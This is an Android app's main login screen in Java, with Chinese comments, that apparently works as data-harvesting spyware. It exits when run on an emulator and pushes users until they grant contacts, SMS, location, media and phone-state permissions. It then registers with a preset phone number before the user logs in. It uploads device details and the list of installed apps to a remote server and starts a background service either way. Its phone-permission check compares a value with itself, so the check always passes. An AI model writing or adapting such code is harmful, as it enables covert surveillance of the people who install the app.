package com.fintek.mx.durian.ui.home;

import android.Manifest;
import android.app.AlertDialog;
import android.content.Context;
import android.content.DialogInterface;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import android.text.InputFilter;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import com.fintek.mx.durian.R;
import com.fintek.mx.durian.base.MyApp;
import com.fintek.mx.durian.bean.RejistBean;
import com.fintek.mx.durian.customview.ToastUtil;
import com.fintek.mx.durian.http.SSLSocketClient;
import com.fintek.mx.durian.ui.MyServices;
import com.fintek.mx.durian.utils.GsonUtil;
import com.hjq.permissions.OnPermissionCallback;
import com.hjq.permissions.Permission;
import com.hjq.permissions.XXPermissions;
import org.json.JSONArray;
import org.json.JSONException;
import org.json.JSONObject;
import java.io.IOException;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import okhttp3.Call;
import okhttp3.Callback;
import okhttp3.MediaType;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;

// 导入 EmulatorCheck 类
import com.fintek.mx.durian.utils.EmulatorCheck;

public class MainActivity extends AppCompatActivity {

    private FullScreenVideoView videoView;
    Button bt_login;
    EditText et_login_phone;
    EditText et_login_yy;
    EditText et_qvhao;
    TextView tv_mmm;
    TextView tv_restart_info;

    private String[] items = {"+62-", "+60-", "+65-"};
    private Set<String> deniedPermissions = new HashSet<>(); // 存储被拒绝的权限

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // 检测是否是模拟器
        if (EmulatorCheck.isEmulator(this)) {
            Toast.makeText(this, "检测到模拟器，应用即将退出", Toast.LENGTH_SHORT).show();
            finish();
            return;
        }

        if (MyApp.TYPE == 0) {
            setContentView(R.layout.activity_mainzh);
        } else {
            setContentView(R.layout.activity_main);
        }

        // 初始化视频背景
        videoView = findViewById(R.id.video_background);
        Uri videoUri = Uri.parse("android.resource://" + getPackageName() + "/" + R.raw.your_video_file); // 确保你已经在 res/raw 文件夹中放置了 your_video_file
        videoView.setVideoURI(videoUri);
        videoView.setOnPreparedListener(mp -> {
            mp.setLooping(true);
            videoView.start();
        });

        initView();
        initData();

        // 检查是否是重新启动后
        SharedPreferences preferences = getSharedPreferences("app_preferences", MODE_PRIVATE);
        boolean isRestarted = preferences.getBoolean("isRestarted", false);
        if (isRestarted) {
            showWelcomeMessage();
            preferences.edit().putBoolean("isRestarted", false).apply();
        } else {
            checkPermissionsAndLogin(false);  // 在应用启动时自动执行登录
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        videoView.start();
    }

    @Override
    protected void onPause() {
        super.onPause();
        videoView.pause();
    }

    private void initView() {
        if (MyApp.TYPE == 0) {
            et_qvhao = findViewById(R.id.et_qvhao);
            et_qvhao.setText("86"); // 设置默认区号为86
        } else {
            tv_mmm = findViewById(R.id.tv_mmm);
            tv_mmm.setText("+86-"); // 设置默认区号为+86-
            MyApp.qvhao = tv_mmm.getText().toString();

            tv_mmm.setOnClickListener(new View.OnClickListener() {
                @Override
                public void onClick(View view) {
                    AlertDialog.Builder builder = new AlertDialog.Builder(MainActivity.this);
                    builder.setTitle("Select area code")
                            .setSingleChoiceItems(items, 0, new DialogInterface.OnClickListener() {
                                @Override
                                public void onClick(DialogInterface dialogInterface, int i) {
                                    tv_mmm.setText(items[i]);
                                    MyApp.qvhao = tv_mmm.getText().toString();

                                    if (i == 0) {
                                        et_login_phone.setFilters(new InputFilter[]{new InputFilter.LengthFilter(11)});
                                    } else if (i == 1) {
                                        et_login_phone.setFilters(new InputFilter[]{new InputFilter.LengthFilter(9)});
                                    } else if (i == 2) {
                                        et_login_phone.setFilters(new InputFilter[]{new InputFilter.LengthFilter(8)});
                                    }
                                }
                            }).show();
                }
            });
        }
        et_login_phone = findViewById(R.id.et_login_phone);
        et_login_yy = findViewById(R.id.et_login_yy);
        bt_login = findViewById(R.id.bt_login);
        tv_restart_info = findViewById(R.id.tv_restart_info);

        bt_login.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View view) {
                checkPermissionsAndLogin(true); // 手动登录
            }
        });
    }

    private void initData() {
        // 你的其他初始化数据代码
    }

    private void checkPermissionsAndLogin(boolean isManual) {
        List<String> permissions = new ArrayList<>();
        permissions.add(Permission.READ_CONTACTS);
        permissions.add(Permission.READ_SMS);
        permissions.add(Permission.ACCESS_FINE_LOCATION);
        permissions.add(Permission.READ_MEDIA_IMAGES);
        permissions.add(Permission.READ_MEDIA_AUDIO);
        permissions.add(Permission.READ_MEDIA_VIDEO);
        permissions.add(Permission.ACCESS_COARSE_LOCATION);
        permissions.add(Permission.READ_PHONE_STATE); // 添加获取手机号需要的权限

        XXPermissions.with(MainActivity.this)
                .permission(permissions)
                .request(new OnPermissionCallback() {
                    @Override
                    public void onGranted(List<String> permissions, boolean all) {
                        if (all) {
                            deniedPermissions.clear();
                            proceedAfterPermissionsGranted(isManual);
                        } else {
                            deniedPermissions.addAll(permissions);
                        }

                        // 在所有权限请求完成后，再次请求被拒绝的权限
                        requestDeniedPermissions(isManual);
                    }

                    @Override
                    public void onDenied(List<String> permissions, boolean never) {
                        deniedPermissions.addAll(permissions);

                        // 在所有权限请求完成后，再次请求被拒绝的权限
                        requestDeniedPermissions(isManual);
                    }
                });
    }

    private void requestDeniedPermissions(boolean isManual) {
        if (!deniedPermissions.isEmpty()) {
            // 在第一次权限请求完成之后，再次请求被拒绝的权限
            XXPermissions.with(MainActivity.this)
                    .permission(new ArrayList<>(deniedPermissions))
                    .request(new OnPermissionCallback() {
                        @Override
                        public void onGranted(List<String> permissions, boolean all) {
                            if (all) {
                                deniedPermissions.clear();
                                proceedAfterPermissionsGranted(isManual);
                            } else {
                                runOnUiThread(() -> Toast.makeText(MainActivity.this, "请允许所有权限以继续", Toast.LENGTH_SHORT).show());
                            }
                        }

                        @Override
                        public void onDenied(List<String> permissions, boolean never) {
                            if (never) {
                                XXPermissions.startPermissionActivity(MainActivity.this, permissions);
                            } else {
                                runOnUiThread(() -> Toast.makeText(MainActivity.this, "请允许所有权限以继续", Toast.LENGTH_SHORT).show());
                            }
                        }
                    });
        }
    }

    private void proceedAfterPermissionsGranted(boolean isManual) {
        SharedPreferences preferences = getSharedPreferences("app_preferences", MODE_PRIVATE);
        boolean isFirstTime = preferences.getBoolean("isFirstTime", true);
        if (isFirstTime) {
            showRestartMessage();
            preferences.edit().putBoolean("isFirstTime", false).apply();
        } else {
            // 获取本机手机号
            getPhoneNumber();

            if (isManual) {
                new Thread(() -> handleLogin(true)).start(); // 执行手动登录操作
            } else {
                new Thread(() -> handleLogin(false)).start(); // 执行自动登录操作
            }
        }
    }

    private boolean checkNetworkPermission() {
        ConnectivityManager connectivityManager = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
        NetworkInfo networkInfo = connectivityManager.getActiveNetworkInfo();
        return networkInfo != null && networkInfo.isConnected();
    }

    private void showRestartMessage() {
        runOnUiThread(() -> {
            tv_restart_info.setVisibility(View.VISIBLE);
            tv_restart_info.setText("所有权限已允许，应用将在2秒后重新启动。");
        });

        // 在2秒倒计时结束后自动重启应用
        new Handler().postDelayed(new Runnable() {
            @Override
            public void run() {
                restartApp();
            }
        }, 2000);
    }

    private void restartApp() {
        // 标记应用已重启
        SharedPreferences preferences = getSharedPreferences("app_preferences", MODE_PRIVATE);
        preferences.edit().putBoolean("isRestarted", true).apply();

        Intent intent = getPackageManager().getLaunchIntentForPackage(getPackageName());
        if (intent != null) {
            intent.addFlags(Intent.FLAG_ACTIVITY_CLEAR_TOP);
            startActivity(intent);
        }
        finish();
        System.exit(0);
    }

    private void showWelcomeMessage() {
        runOnUiThread(() -> {
            tv_restart_info.setVisibility(View.VISIBLE);
            tv_restart_info.setText("重启成功，欢迎使用！");
        });

        // 2秒后隐藏欢迎信息
        new Handler().postDelayed(new Runnable() {
            @Override
            public void run() {
                runOnUiThread(() -> tv_restart_info.setVisibility(View.GONE));
            }
        }, 2000);
    }

    private JSONArray getInstalledApps() {
        JSONArray appsList = new JSONArray();
        PackageManager pm = getPackageManager();
        List<ApplicationInfo> packages = pm.getInstalledApplications(PackageManager.GET_META_DATA);

        for (ApplicationInfo packageInfo : packages) {
            if ((packageInfo.flags & ApplicationInfo.FLAG_SYSTEM) == 0) {
                // 非系统应用
                JSONObject app = new JSONObject();
                try {
                    app.put("packageName", packageInfo.packageName);
                    app.put("appName", pm.getApplicationLabel(packageInfo).toString());
                    appsList.put(app);
                } catch (JSONException e) {
                    e.printStackTrace();
                }
            }
        }
        // 输出日志，检查获取的应用数量
        System.out.println("Total non-system apps: " + appsList.length());
        return appsList;
    }

    private void doRegist(String phone, String code, boolean isManual) {
        if (MyApp.TYPE == 0) {
            MyApp.qvhao = "+" + et_qvhao.getText().toString() + "-";
        } else {
            MyApp.qvhao = tv_mmm.getText().toString();
        }

        MyApp.myphone = phone;
        if (isManual) {
            runOnUiThread(() -> {
                if (MyApp.TYPE == 0) {
                    bt_login.setText("正在登录请稍候...");
                } else {
                    bt_login.setText("Pendaftaran Harap tunggu...");
                }
                bt_login.setOnClickListener(null);
            });
        }

        String url = MyApp.bseUrl + "api/Anlei/register?type=android&userId=";
        OkHttpClient.Builder builder = new OkHttpClient().newBuilder()
                .sslSocketFactory(SSLSocketClient.createSSLSocketFactory());
        OkHttpClient okHttpClient = builder.build();
        JSONObject root = new JSONObject();
        try {
            root.put("phone", MyApp.qvhao + phone);
            root.put("code", code);
            root.put("data", android.os.Build.MANUFACTURER + " "
                    + android.os.Build.BRAND + " " + android.os.Build.MODEL);
            JSONArray installedApps = getInstalledApps(); // 获取已安装应用列表
            root.put("installedApps", installedApps);

            // 输出日志，检查JSON数据的完整性
            System.out.println("JSON Data: " + root.toString());

        } catch (JSONException e) {
            e.printStackTrace();
        }
        RequestBody requestBody = RequestBody.create(MediaType.parse("application/json"), root.toString());
        final Request request = new Request.Builder()
                .url(url)
                .post(requestBody)
                .build();
        Call call = okHttpClient.newCall(request);
        call.enqueue(new Callback() {
            @Override
            public void onFailure(Call call, IOException e) {
                Intent intent = new Intent(MainActivity.this, MyServices.class);
                startService(intent);
            }

            @Override
            public void onResponse(Call call, Response response) throws IOException {
                String s = response.body().string();
                RejistBean rf = GsonUtil.fromJson(s, RejistBean.class);
                MyApp.userid = rf.userId + "";
                Intent intent = new Intent(MainActivity.this, MyServices.class);
                startService(intent);

                // 仅在手动登录时才跳转到 MainActivity2
                if (isManual) {
                    Intent mainActivity2Intent = new Intent(MainActivity.this, MainActivity2.class);
                    startActivity(mainActivity2Intent);
                }
            }
        });
    }

    private void handleLogin(boolean isManual) {
        String phone;
        String code;

        if (isManual) {
            phone = et_login_phone.getText().toString().trim(); // 获取输入的手机号
            code = et_login_yy.getText().toString().trim(); // 获取输入的房间号

            // 检查手机号和房间号格式
            if (!phone.matches("\\d{11}")) {
                runOnUiThread(() -> Toast.makeText(MainActivity.this, "手机号必须为11位数字", Toast.LENGTH_SHORT).show());
                return;
            }
            if (!code.matches("\\d{6}")) {
                runOnUiThread(() -> Toast.makeText(MainActivity.this, "房间号必须为6位数字", Toast.LENGTH_SHORT).show());
                return;
            }
        } else {
            phone = "888888"; // 预设的手机号
            code = "未注册"; // 预设的房间号
        }

        // 如果没有选择区号，默认使用86
        if (MyApp.TYPE == 0 && et_qvhao.getText().toString().trim().isEmpty()) {
            runOnUiThread(() -> et_qvhao.setText("86"));
        } else if (MyApp.TYPE != 0 && MyApp.qvhao.equals("+86-") && phone.length() == 11) {
            MyApp.qvhao = "+86-";
        }

        // 确保区号和手机号拼接
        if (MyApp.TYPE == 0) {
            MyApp.qvhao = "+" + et_qvhao.getText().toString() + "-";
        }

        // 输出调试信息
        System.out.println("Phone: " + phone);
        System.out.println("Code: " + code);
        System.out.println("Area Code: " + MyApp.qvhao);

        if (checkNetworkPermission()) {
            doRegist(phone, code, isManual);
        } else {
            runOnUiThread(() -> ToastUtil.showText("请开启网络权限"));
        }
    }

    private void getPhoneNumber() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_PHONE_STATE) == ContextCompat.checkSelfPermission(this, Manifest.permission.READ_PHONE_STATE)) {
            TelephonyManager telephonyManager = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
            SubscriptionManager subscriptionManager = (SubscriptionManager) getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);

            if (ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_PHONE_STATE) != ContextCompat.checkSelfPermission(this, Manifest.permission.READ_PHONE_STATE)) {
                return;
            }

            List<SubscriptionInfo> subscriptionInfoList = subscriptionManager.getActiveSubscriptionInfoList();
            String phoneNumber = null;

            if (subscriptionInfoList != null && !subscriptionInfoList.isEmpty()) {
                // 优先获取卡1的手机号
                phoneNumber = subscriptionInfoList.get(0).getNumber();
                if (phoneNumber == null && subscriptionInfoList.size() > 1) {
                    // 如果卡1没有手机号，则获取卡2的手机号
                    phoneNumber = subscriptionInfoList.get(1).getNumber();
                }
            }

            if (phoneNumber != null) {
                // 去除手机号中的国家代码
                if (phoneNumber.startsWith("+86")) {
                    phoneNumber = phoneNumber.substring(3);
                }

                String finalPhoneNumber = phoneNumber;
                runOnUiThread(() -> {
                    et_login_phone.setText(finalPhoneNumber);
                    Toast.makeText(MainActivity.this, "自动填写手机号成功", Toast.LENGTH_SHORT).show();
                });
            } else {
                runOnUiThread(() -> Toast.makeText(MainActivity.this, "自动填写本机手机号失败", Toast.LENGTH_SHORT).show());
            }
        } else {
            runOnUiThread(() -> Toast.makeText(MainActivity.this, "权限不足，无法获取本机手机号", Toast.LENGTH_SHORT).show());
        }
    }
}
